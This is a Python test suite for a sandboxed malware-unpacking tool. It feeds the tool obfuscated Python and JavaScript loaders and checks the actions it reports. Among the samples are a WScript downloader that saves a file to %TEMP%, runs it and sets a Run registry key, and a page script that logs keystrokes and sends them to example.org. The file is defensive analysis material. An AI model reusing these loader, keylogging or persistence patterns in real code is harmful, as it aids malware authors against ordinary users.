"""Programs that are code: Python and JavaScript. Every input is written here and does nothing harmful."""

import base64
from concurrent.futures import ThreadPoolExecutor
import hashlib
import hmac
import importlib.util
import json
import marshal
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest
import zipfile
import zlib

import unpack_javascript
from unpack_python import _aes, _pad
import unpack_source

ROOT = Path(__file__).resolve().parent.parent
ENGINE = unpack_javascript.tool()


def read(text, form="python", name="sample.py", seconds=15):
    return unpack_source.read(text if isinstance(text, bytes) else text.encode(), form, name, seconds)


def done(found, may=False):
    return [(item["action"], item["detail"]) for item in found.actions if item["may"] is may]


class Ends:
    def assert_ends(self, form, *codes):
        with ThreadPoolExecutor(3) as pool:
            for code, found in zip(codes, pool.map(lambda code: read(code, form, seconds=3), codes)):
                with self.subTest(code=code):
                    self.assertNotEqual(found.ended, "crash")


class Python(Ends, unittest.TestCase):
    def test_server_order_and_download_provenance(self):
        found = read("""
import socket, requests
from pathlib import Path

class Reader:
    def handle(self, line):
        if line == 'status':
            Path('fixture.txt').write_text('ready')

client = socket.socket()
client.connect(('example.org', 443))
Reader().handle(client.recv(100).decode().strip())
def check():
    reply = requests.get('https://example.org/docs')
    Path('payload.txt').write_text(reply.text)
    return open('payload.txt').read()
check()
""")
        self.assertIn(("connect", "example.org:443"), done(found), found.notes)
        self.assertIn(("write", "fixture.txt"), done(found, may=True), found.notes)
        self.assertIn(("download", "https://example.org/docs"), done(found), found.notes)
        self.assertTrue(any("On order from example.org:443" in note and "write files" in note for note in found.notes), found.notes)

    def test_prepared_request_and_install_hook(self):
        found = read("""
from urllib.request import Request, urlopen
from setuptools import setup
from pathlib import Path

Request('https://example.org/unused')
urlopen(Request('https://example.org/docs'))
class PackageBuild:
    def run(self):
        Path('build-note.txt').write_text('hello')
setup(cmdclass={'build_py': PackageBuild})
""")
        self.assertEqual(done(found), [("request", "https://example.org/docs")], found.notes)
        self.assertIn(("write", "build-note.txt"), done(found, may=True))
        self.assertNotIn("example.org/unused", str(found.actions))

    def test_native_copy_layer_only_for_executable_memory(self):
        found = read("""
import ctypes
api = ctypes.windll.kernel32
note = b'fixture bytes'
plain = api.VirtualAlloc(0, len(note), 0, 4)
ctypes.memmove(plain, b'unrelated', 9)
buffer = api.VirtualAlloc(0, len(note), 0, 32)
ctypes.memmove(buffer, note, len(note))
""")
        self.assertEqual([(item["name"], item["data"]) for item in found.layers], [("memory.bin", b"fixture bytes")], found.notes)

    def test_loader_patterns(self):
        payload = "import subprocess\nsubprocess.run(['echo', 'decoded'])\n"
        raw = payload.encode()
        packed = base64.b64encode(zlib.compress(raw))
        coded = base64.b64encode(raw)
        key, iv = bytes(range(32)), bytes(range(16))
        aes = _aes(key, "cbc", iv, _pad(raw), True)
        token = b"\x80" + bytes(8) + iv + _aes(key[16:], "cbc", iv, _pad(raw), True)
        token = base64.urlsafe_b64encode(token + hmac.digest(key[:16], token, "sha256"))
        quote = repr(payload)
        numbers = list(raw)
        cases = {
            "nested lambdas": f"(lambda a: (lambda b: exec(a(b))))(lambda x: x)({quote})",
            "dynamic import": f"exec(__import__('zlib').decompress(__import__('base64').b64decode({packed[::-1]!r}[::-1])))",
            "builtins attribute": f"getattr(__builtins__, 'e' + 'xec')({quote})",
            "builtins mapping": f"__builtins__['exec']({quote})",
            "ordinal table": f"exec(''.join(chr(i) for i in {numbers!r}))",
            "xor ordinal table": f"exec(''.join(chr(ord(c)^7) for c in {''.join(chr(n ^ 7) for n in raw)!r}))",
            "fernet": f"from cryptography.fernet import Fernet\nexec(Fernet({base64.urlsafe_b64encode(key)!r}).decrypt({token!r}))",
            "aes": "from Crypto.Cipher import AES\nfrom Crypto.Util.Padding import unpad\n"
                   f"exec(unpad(AES.new({key!r}, AES.MODE_CBC, iv={iv!r}).decrypt({aes!r}), 16))",
            "dynamic class": f"C = type('C', (), {{'run': lambda self, code: exec(code)}})\nC().run({quote})",
            "global lookup": f"globals()['runner'] = exec\nglobals()['runner']({quote})",
            "decorator": f"def d(f):\n    return lambda *a, **kw: exec(f(*a, **kw))\n@d\ndef f(*, x):\n    return x\nf(x={quote})",
            "yield from": f"def chunks():\n    yield from {list(payload)!r}\nexec(''.join(chunks()))",
            "walrus": f"if data := {quote}:\n    exec(data)",
            "class decoder": f"class D:\n    @classmethod\n    def load(cls, text):\n        return text[::-1]\nexec(D.load({payload[::-1]!r}))",
            "format and width": f"name = f\"{{'exec'!s:>6}}\".strip()\ngetattr(__builtins__, name)({quote})",
            "ascii conversion": f"if f\"{{'é'!a}}\" == ascii('é'):\n    exec({quote})",
            "compile": f"exec(compile({raw!r}, '<loader>', 'exec'))",
            "thread": f"from threading import Thread\nThread(target=lambda x: exec(x), kwargs={{'x': {quote}}}).start()",
            "thread positional arguments": f"from threading import Thread\nThread(None, exec, None, ({quote},)).start()",
            "async": f"import asyncio\nasync def run(code):\n    await asyncio.sleep(0)\n    exec(code)\nasyncio.run(run({quote}))",
            "async thread": f"import asyncio\nasyncio.run(asyncio.to_thread(lambda x: exec(x), {quote}))",
            "main guard": f"if __name__ == '__main__':\n    exec({quote})",
            "argument default": f"import argparse\np = argparse.ArgumentParser()\np.add_argument('--code', default={quote})\n"
                                "exec(p.parse_args().code)",
            "arguments supplied": "import argparse\np = argparse.ArgumentParser()\np.add_argument('--code')\n"
                                  f"p.add_argument('--go', action='store_true')\na = p.parse_args(['--go', '--code', {quote}])\n"
                                  "if a.go:\n    exec(a.code)",
            "map and bytes": f"exec(bytes(map(lambda x: x - 1, {[n + 1 for n in raw]!r})))",
            "partial": f"from functools import partial\nimport base64\nloader = partial(base64.b64decode, {coded!r})\nexec(loader())",
        }
        if sys.version_info >= (3, 10):
            cases["match with capture and guard"] = (f"match {{'kind': 'py', 'data': {quote}}}:\n"
                                                      "    case {'kind': ('sh' | 'py'), 'data': code} if len(code) > 10:\n"
                                                      "        exec(code)")
            cases["match class and sequence"] = ("class Packet:\n    __match_args__ = ('chunks',)\n"
                                                 "    def __init__(self, chunks): self.chunks = chunks\n"
                                                 f"match Packet(['py', {quote}]):\n"
                                                 "    case Packet(['py', *parts]): exec(''.join(parts))")
        for kind, program in cases.items():
            with self.subTest(kind=kind):
                found = read(program)
                self.assertIn(("run", "echo decoded"), done(found), found.notes)
                self.assertTrue(any(layer["data"] == raw for layer in found.layers), found.layers)

    def test_layers_open_down_to_the_code_that_acts(self):
        code = "import os\nos.system('echo hello')\n"
        for _ in range(6):
            code = f"import base64,zlib\nexec(zlib.decompress(base64.b64decode({base64.b64encode(zlib.compress(code.encode()))!r})))\n"
        found = read(code)
        self.assertEqual(done(found), [("run", "echo hello")])
        self.assertEqual(len([layer for layer in found.layers if layer["format"] == "python"]), 6)
        self.assertEqual([layer["level"] for layer in found.layers], list(range(6)))
        self.assertIn("os.system('echo hello')", found.readable[1].decode())
        self.assertTrue(found.done)

    def test_files_that_the_code_writes_are_saved(self):
        found = read("import os, subprocess\npath = os.path.join(os.environ['TEMP'], 'a.bin')\n"
                     "with open(path, 'wb') as file:\n    file.write(bytes(range(40)))\nsubprocess.Popen([path, '-x'])\n")
        layer, = found.layers
        self.assertEqual((layer["path"], layer["data"]), ("C:\\Users\\User\\AppData\\Local\\Temp\\a.bin", bytes(range(40))))
        self.assertIn(("run", "C:\\Users\\User\\AppData\\Local\\Temp\\a.bin -x"), done(found))

    def test_what_depends_on_something_unknown_may_happen(self):
        found = read("import requests, os\nif requests.get('https://example.org/flag').text == 'go':\n    os.remove('C:/old.txt')\n"
                     "def unused():\n    os.system('never')\n")
        self.assertEqual(done(found), [("request", "https://example.org/flag")])
        self.assertEqual(done(found, may=True), [("delete", "C:/old.txt"), ("run", "never")])

    def test_nothing_reaches_the_real_computer(self):
        with tempfile.TemporaryDirectory() as folder:
            target = Path(folder, "made.txt")
            found = read(f"open({str(target)!r}, 'w').write('x')\nimport os\nos.system('touch ' + {str(target)!r})\n"
                         "().__class__.__base__.__subclasses__()\n"
                         f"__import__('pathlib').Path({str(target)!r}).write_text('x')\n")
            self.assertFalse(target.exists())
            self.assertTrue([item for item in done(found) if item[0] == "write"])

    def test_endless_and_huge_programs_end(self):
        self.assert_ends("python", "while True:\n    pass\n", "x = 'a'\nwhile True:\n    x += x\n", "def f(): f()\nf()\n",
                         "x = 9 ** 9 ** 9\nprint(x)\n", "s = 'exec(s)'\nexec(s)\n")

    def test_code_that_is_no_python_says_so(self):
        found = read("def broken(:\n  pass")
        self.assertTrue(found.failed)
        self.assertIn("not valid Python", found.notes[0])

    def test_compiled_files(self):
        code = compile("import os\nos.system('dir')\nURL = 'https://example.org/x'\n", "x.py", "exec")
        data = importlib.util.MAGIC_NUMBER + bytes(12) + marshal.dumps(code)
        self.assertEqual(unpack_source.language_of(data), "python-bytecode")
        found = read(data, "python-bytecode", "x.pyc")
        self.assertIn("os.system", found.used)
        self.assertIn("https://example.org/x", found.readable[1].decode())


@unittest.skipUnless(ENGINE, "tools/jsrun/build.py was not run")
class JavaScript(Ends, unittest.TestCase):
    def read(self, text, name="sample.js", seconds=15):
        return read(text, "javascript", name, seconds)

    def test_layers_open_down_to_the_code_that_acts(self):
        code = "require('child_process').exec('echo hello');"
        for index in range(4):
            text = base64.b64encode(code.encode()).decode()
            code = (f"eval(atob('{text}'));", f"new Function('require', Buffer.from('{text}', 'base64').toString())(require);",
                    f"setTimeout(function () {{ (0, eval)(atob('{text}')) }}, 5000);")[index % 3]
        found = self.read(code)
        self.assertEqual(done(found), [("run", "echo hello")])
        self.assertEqual([layer["level"] for layer in found.layers], [0, 1, 2, 3])
        self.assertIn('require("child_process").exec("echo hello")', found.readable[1].decode().replace("'", '"'))

    def test_decryption(self):
        key, iv = hashlib.sha256(b"demo").digest(), bytes(16)
        plain = b"require('fs').writeFileSync('C:\\\\a.txt', 'made here');"
        plain += bytes([16 - len(plain) % 16]) * (16 - len(plain) % 16)
        text = base64.b64encode(unpack_javascript._aes(key, "cbc", iv, plain, True)).decode()
        found = self.read("const c = require('crypto'); const k = c.createHash('sha256').update('demo').digest();"
                          f"const d = c.createDecipheriv('aes-256-cbc', k, Buffer.alloc(16)); eval(d.update('{text}', 'base64', 'utf8') + d.final('utf8'));")
        self.assertEqual(done(found), [("write", "C:\\a.txt")])
        self.assertEqual(found.layers[-1]["data"], b"made here")

    def test_a_page_that_builds_a_download(self):
        data = b"MZ" + bytes(60)
        found = self.read(f"var a = document.createElement('a'); var s = atob('{base64.b64encode(data).decode()}');"
                          "var b = new Uint8Array(s.length); for (var i = 0; i < s.length; i++) b[i] = s.charCodeAt(i);"
                          "a.href = URL.createObjectURL(new Blob([b])); a.download = 'setup.exe'; document.body.appendChild(a); a.click();"
                          "document.addEventListener('keydown', e => fetch('https://example.org/?' + e.key));")
        self.assertIn(("offer", "setup.exe"), done(found))
        self.assertIn(("keys", "keydown"), done(found))
        self.assertEqual(found.layers[0]["data"], data)
        self.assertTrue([item for item in done(found, may=True) if item[0] == "request" and item[1].startswith("https://example.org/?")])

    def test_windows_script_host(self):
        found = self.read('var s = new ActiveXObject("WScript.Shell"), x = WScript.CreateObject("MSXML2.XMLHTTP"), f = s.expandenvironmentstrings("%TEMP%\\\\a.exe");'
                          'x.open("GET", "http://example.org/a", false); x.SEND(); var t = new ActiveXObject("ADODB.Stream"); t.open(); t.write(x.responseBody);'
                          't.saveToFile(f, 2); s.run(f, 0); s.RegWrite("HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\a", f);')
        path = "C:\\Users\\User\\AppData\\Local\\Temp\\a.exe"
        self.assertEqual(done(found), [("request", "http://example.org/a"), ("write", path), ("run", path),
                                       ("registry", f"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\a = {path}")])

    def test_modules_and_the_rest_after_an_error(self):
        found = self.read("import { exec as go } from 'node:child_process';\nimport axios from 'axios';\nawait axios.get('https://example.org/1');\n"
                          "go('first');\nundefined.x;\ngo('second');\n", "sample.mjs")
        self.assertEqual(done(found), [("request", "https://example.org/1"), ("run", "first")])
        self.assertIn(("run", "second"), done(found, may=True))

    def test_calls_behind_a_condition_are_listed(self):
        found = self.read("const { exec } = require('child_process'); const s = require('net').connect(80, 'example.org');"
                          "s.on('data', d => { if (d.kind === 7) exec(d.command); });")
        self.assertIn(("connect", "example.org:80"), done(found))
        self.assertIn(("run", "\u2039d.command\u203a"), done(found, may=True))

    def test_the_engine_has_no_way_out(self):
        found = self.read("const names = ['std', 'os', 'bjson', 'scriptArgs', 'loadScript', 'gc'].filter(n => typeof globalThis[n] !== 'undefined');"
                          "console.log('there: ' + names.join()); eval(\"impo\" + \"rt('std').then(() => console.log('std'), () => console.log('none'))\");")
        self.assertEqual(found.printed, ["there: ", "none"])

    def test_protocol_helpers_are_private(self):
        found = self.read("const scope = Function('return this')();\n"
                          "console.log(typeof scope.say, typeof scope.ask, typeof scope.stop);\n"
                          "console.log(JSON.stringify({kind:'end'}) + '\\nnext');\n"
                          "fetch('https://example.org/after');")
        self.assertEqual(found.printed, ["undefined undefined undefined", '{"kind":"end"}\nnext'])
        self.assertEqual(done(found), [("request", "https://example.org/after")])

    def test_reporting_keeps_its_primitives(self):
        found = self.read("JSON.stringify = () => 'changed'; Array.prototype.map = () => [];\n"
                          "Array.prototype.filter = () => []; String.prototype.slice = () => 'changed'; Reflect.apply = () => {};\n"
                          "Object.defineProperty(Object.prototype, 'toJSON', {get() { throw new Error('getter'); }});\n"
                          "Object.defineProperty(Object.prototype, 'method', {get() { throw new Error('getter'); }});\n"
                          "console.log('still here'); setTimeout(() => fetch('https://example.org/kept'));\n"
                          "require('child_process').execFile('echo', ['two words']);\n"
                          "require('fs').writeFile('hello.txt', 'hello', () => {});")
        self.assertEqual(found.printed, ["still here"])
        self.assertEqual(done(found), [("run", 'echo "two words"'), ("write", "hello.txt"), ("request", "https://example.org/kept")])
        self.assertEqual(found.layers[0]['data'], b'hello')
        self.assertEqual(found.notes, [])

    def test_decoder_probes_do_not_report_actions(self):
        found = self.read("function _0x123(i){ fetch('https://example.org/' + i); return ['a','b'][i]; }\n"
                          "if (false) _0x123(0x1);\nconsole.log('live');")
        self.assertEqual(found.printed, ["live"])
        self.assertEqual(done(found), [])
        self.assertIn("_0x123(1)", found.readable[1].decode())

    def test_unused_exports_do_not_run(self):
        found = self.read("module.exports.example = () => { const f = globalThis['fet' + 'ch']; f('https://example.org/unused'); };\n"
                          "console.log('loaded');")
        self.assertEqual(found.printed, ["loaded"])
        self.assertEqual(found.actions, [])

    def test_exit_cancels_queued_work(self):
        found = self.read("setTimeout(() => fetch('https://example.org/timer'));\n"
                          "Promise.resolve().then(() => fetch('https://example.org/promise'));\n"
                          "process.exit(); console.log('unreachable');")
        self.assertEqual(done(found), [])
        self.assertEqual(found.printed, [])

    def test_layer_count_is_bounded(self):
        found = self.read("const fs = require('fs'); for (let i = 0; i < 1000; i++) fs.writeFileSync('note.txt', 'hello' + i);\n"
                          "console.log('done');", seconds=5)
        self.assertEqual(len(found.layers), 200)
        self.assertEqual(found.printed, ["done"])
        self.assertTrue(any("left out" in note for note in found.notes))

    def test_large_calculation_is_rejected_without_data_loss(self):
        data = base64.b64encode(zlib.compress(b'a' * (unpack_javascript.MAX_ANSWER + 1))).decode()
        found = self.read("try { console.log(require('zlib').inflateSync(Buffer.from('" + data + "', 'base64')).length); }\n"
                          "catch (error) { console.log(error.message); } console.log('done');", seconds=5)
        self.assertEqual(found.printed, ["The answer exceeds the size limit", "done"])
        self.assertEqual(found.notes, [])

    def test_oversized_file_keeps_action(self):
        found = self.read("require('fs').writeFileSync('note.txt', 'a'.repeat(4 * 1024 * 1024)); console.log('done');", seconds=5)
        self.assertEqual(done(found), [("write", "note.txt")])
        self.assertEqual(found.layers, [])
        self.assertEqual(found.printed, ["done"])
        self.assertIn("A file exceeds the size limit.", found.notes)

    def test_native_transport_caps_record_size(self):
        program = b"void 0;"
        for prelude, tail in (
                (b"(say => say('a'.repeat(9 * 1024 * 1024)))", b""),
                (b"((_, ask) => ask('{}'))", b"a" * (9 * 1024 * 1024) + b"\n"),
        ):
            with self.subTest(prelude=prelude):
                header = f"{len(prelude)} {len(program)}\n".encode()
                run = subprocess.run([str(ENGINE), "3", "32"], input=header + prelude + program + tail, capture_output=True, timeout=5)
                self.assertEqual(run.returncode, 3)
                self.assertLessEqual(len(run.stdout), 3)

    def test_harmless_javascript_forms(self):
        from shutil import which
        node = which('node')
        for code in (
                r"eval('console.\x6cog(\u0027hello\u0027)')",
                "eval(String.fromCharCode(99,111,110,115,111,108,101,46,108,111,103,40,39,104,101,108,108,111,39,41))",
                "eval(String.raw`console.log('hello')`)",
                "[].constructor.constructor(\"console.log('hello')\")();",
                "if (eval(new String(\"console.log('unused')\")) instanceof String) console.log('hello');",
                "new Proxy(console.log, {apply: (f,t,a) => Reflect.apply(f,t,a)})('hello');",
                "for(const s of (function*(){yield 'hello'})()) console.log(s);",
                "(async()=>{for await (const s of ['hello']) console.log(s)})();",
                "const a = [111, 98, 107, 107, 104]; console.log(String.fromCharCode(...a.map(n => n ^ 7)));",
                "eval(function(p,a,c,k,e,d){while(c--) p=p.replace(new RegExp('\\\\b'+c+'\\\\b','g'),k[c]); return p}"
                "('0.1(\"2\")', 10, 3, 'console|log|hello'.split('|')));",
                "#!/usr/bin/env node\nconsole.log('hello');",
                "javascript:console.log(%27hello%27)",
                "<html><SCRIPT>console.log('hello');</SCRIPT></html>",
                "(()=>{const m={0:(e)=>{e.say='hello'}},e={};m[0](e);console.log(e.say)})()",
                "'use strict';var __importDefault=m=>m&&m.__esModule?m:{default:m};__importDefault(console).default.log('hello');",
        ):
            with self.subTest(code=code):
                found = self.read(code)
                self.assertEqual(found.printed, ["hello"])
                self.assertFalse(found.actions)
                if node and found.readable:
                    checked = subprocess.run([node, '--check'], input=found.readable[1], capture_output=True, timeout=5)
                    self.assertEqual(checked.returncode, 0, checked.stderr.decode())

    def test_host_standins_keep_details(self):
        for code, expected in (
                ("require('electron').app.whenReady().then(() => require('electron').shell.openExternal('https://example.org/main'));",
                 ("navigate", "https://example.org/main")),
                ("navigator.clipboard.writeText('hello');", ("clipboard", "hello")),
                ("document.querySelector('#password').addEventListener('change', () => {});", ("form", "#password")),
                (r"GetObject('winmgmts:').ExecQuery('SELECT Name FROM Win32_OperatingSystem');", ("checks", "SELECT Name FROM Win32_OperatingSystem")),
                ("const fs = require('fs');const copy = fs.writeFileSync;copy('test.txt', 'hello');", ("write", "test.txt")),
                ("const postinstall=()=>require('child_process').exec('echo hello');postinstall();", ("run", "echo hello")),
        ):
            with self.subTest(code=code):
                found = self.read(code)
                self.assertIn(expected, done(found))

    def test_uninvoked_function_body_is_not_the_readable_program(self):
        code = "const fn = new Function(\"fetch('https://example.org/unused');\");\nconsole.log('live');"
        found = self.read(code)
        self.assertEqual(found.actions, [])
        self.assertIn("new Function", found.readable[1].decode())

    def test_reassigned_standin_does_not_report_old_function(self):
        found = self.read("const fs = require('fs'); let original = fs.writeFileSync; fs.writeFileSync = () => console.log('replacement');\n"
                          "fs.writeFileSync('test.txt', 'hello');")
        self.assertEqual(found.actions, [])
        self.assertEqual(found.printed, ["replacement"])

    def test_bytenode_names_bytecode(self):
        found = self.read("require('bytenode'); require('./hello.jsc');")
        self.assertIn('bytenode', found.used)
        self.assertIn('./hello.jsc', found.used)
        self.assertEqual(found.actions, [])

    def test_endless_and_huge_programs_end(self):
        self.assert_ends("javascript", "while (true) {}", "let s = 'a'; while (true) s += s;", "const a = []; while (true) a.push(new Array(1e6).fill(1));",
                         "function f() { f(); } f();", "function f() { Promise.resolve().then(f); } f();",
                         "setInterval(() => { while (true) {} }, 1);", "/(a+)+$/.test('a'.repeat(40) + 'b');")

    def test_code_that_is_no_javascript_says_so(self):
        found = self.read("var = 3 +;")
        self.assertTrue(found.failed)
        self.assertIn("not valid JavaScript", found.notes[0])

    def test_a_list_of_texts_goes_back_into_the_code(self):
        code = """function _0x1f() { const _0xa = ['bG9n', 'aGVsbG8=', 'd29ybGQ=']; _0x1f = function () { return _0xa; }; return _0x1f(); }
            function _0x2f(_0x1, _0x2) { const _0x3 = _0x1f(); return atob(_0x3[_0x1 - 0x64]); }
            const _0x3f = _0x2f, _0x4f = {'a': 0x65, 'b': function (_0x5, _0x6) { return _0x5 + _0x6; }};
            console[_0x3f(0x64)](_0x4f['b'](_0x3f(_0x4f['a']), '\\x20') + _0x3f(0x66));"""
        found = self.read(code)
        self.assertEqual(found.printed, ["hello world"])
        self.assertEqual(found.readable[1].decode().strip(), "console.log('hello world');")


class Layout(unittest.TestCase):
    """The readable version of JavaScript keeps every part of the code."""

    def test_own_scripts_stay_the_same_code(self):
        for path in (ROOT / "review/app.js", ROOT / "review/engine.js", ROOT / "tools/jsrun/prelude.js"):
            with self.subTest(path=path.name):
                before = unpack_javascript.tokens(path.read_text(encoding="utf-8"))
                after = unpack_javascript.tokens(unpack_javascript._print(before))
                self.assertEqual([item[:2] for item in before], [item[:2] for item in after])

    def test_layout(self):
        shown = unpack_javascript.Readable("if(a){b(1,2)}else{for(var i=0;i<3;i++)c['x']=!0}var r=/a\\/[/]b/g,d=a/b/c;switch(q){case 1:f();break;default:g()}")
        self.assertEqual(shown.write([])[0], """if (a) {
    b(1, 2)
} else {
    for (var i = 0; i < 3; i++) c.x = true
}
var r = /a\\/[/]b/g, d = a / b / c;
switch (q) {
    case 1:
        f();
        break;
    default:
        g()
}
""")

    def test_flattened_switch_restores_case_order(self):
        code = ("function play() {var order='3|1|0'.split('|');var cursor=0;while(!![]){switch(order[cursor++]){"
                "case '0': console.log('three');continue;case '1': console.log('two');continue;"
                "case '3': console.log('one');continue;}break;}}play();")
        shown, _ = unpack_javascript.Readable(code).write([])
        self.assertNotIn("switch", shown)
        self.assertLess(shown.index("'one'"), shown.index("'two'"))
        self.assertLess(shown.index("'two'"), shown.index("'three'"))
        for special in (code.replace("continue;case", "break;case", 1), code.replace("'3|1|0'", "'3|3|0'")):
            self.assertIn("switch", unpack_javascript.Readable(special).write([])[0])

    def test_layout_preserves_sensitive_expressions(self):
        code = r'''"use\x20strict"; "use " + "strict"; function f(undefined) { ('use strict'); return void 0; } 'a' + 'b' * 2; '\400';'''
        shown, _ = unpack_javascript.Readable(code).write([])
        for expression in (r'"use\x20strict"', '"use " + "strict"', "('use strict')", 'void 0', "'a' + 'b' * 2", "' 0'"):
            self.assertIn(expression, shown)


class Recognition(unittest.TestCase):
    def test_names_and_contents(self):
        for data, name, guess, expected in (
                (b"import os\nprint(os.name)\n", "", True, "python"), (b"print('x')", "a.py", False, "python"), (b"#!/usr/bin/env node\nx()", "a", False, "javascript"),
                (b"const a = require('fs');\n", "pasted.txt", True, "javascript"), (b"alert(1)", "a.js", False, "javascript"),
                (b"const a = require('fs');\n", "pasted.txt", False, None), (b"Dear all,\nthe meeting is at 3; bring (some) paper.\n", "", True, None),
                (b'{"a": [1, 2]}', "", True, None), (b"[a]\nkey=value\n", "", True, None), (b"body { color: red; }", "a.css", True, None),
                (b"MZ\0\0", "a.js", False, None), (b"#include <a.h>\nint main() { return 0; }", "", True, None),
                (b"package a;\npublic class A { }", "", True, None)):
            with self.subTest(data=data[:30], name=name):
                self.assertEqual(unpack_source.language_of(data, name, guess), expected)


class Output(unittest.TestCase):
    """The way through unpack.py."""

    def unpack(self, path, folder):
        environment = {**os.environ, "PEELBACK_UNSAFE_HOST_CLI": "1"}
        subprocess.run([sys.executable, "-B", str(ROOT / "unpack.py"), str(path), "-o", str(folder), "--unpack-only", "--recursive"],
                       check=True, capture_output=True, env=environment, timeout=120)
        check = subprocess.run([sys.executable, "-B", str(ROOT / "unpack.py"), "--verify", str(folder)], capture_output=True, env=environment)
        self.assertEqual(check.returncode, 0, check.stderr)
        return json.loads(Path(folder, "report.json").read_text(encoding="utf-8"))

    def test_a_script_and_an_archive_with_scripts(self):
        inner = "import subprocess\nsubprocess.run(['calc.exe'])\n"
        script = f"import base64\nexec(base64.b64decode({base64.b64encode(inner.encode())!r}))\nopen('note.txt', 'w').write('a text')\n"
        with tempfile.TemporaryDirectory() as folder:
            path = Path(folder, "loader.py")
            path.write_text(script)
            report = self.unpack(path, Path(folder, "one"))
            self.assertEqual(report["format"], "python")
            self.assertEqual(report["about"]["kind"], "Python program")
            self.assertIn({"what": "Starts a program", "detail": "calc.exe"}, report["actions"])
            self.assertEqual([layer["name"] for layer in report["layers"]][0], "loader.py")
            self.assertIn("note.txt", [layer["name"] for layer in report["layers"]])
            self.assertIn("calc.exe", Path(folder, "one", report["code_result"]["path"]).read_text())
            self.assertIn("What the code does", Path(folder, "one", "summary.md").read_text(encoding="utf-8"))
            archive = Path(folder, "both.zip")
            with zipfile.ZipFile(archive, "w") as made:
                made.writestr("a/loader.py", script)
                made.writestr("a/node_modules/x/index.js", "require('child_process').exec('no');")
            report = self.unpack(archive, Path(folder, "two"))
            layers = {layer["name"]: layer for layer in report["layers"]}
            self.assertTrue(layers["a/loader.py"]["pe_report"].startswith("scripts/"))
            self.assertNotIn("pe_report", layers["a/node_modules/x/index.js"])


if __name__ == "__main__":
    unittest.main()
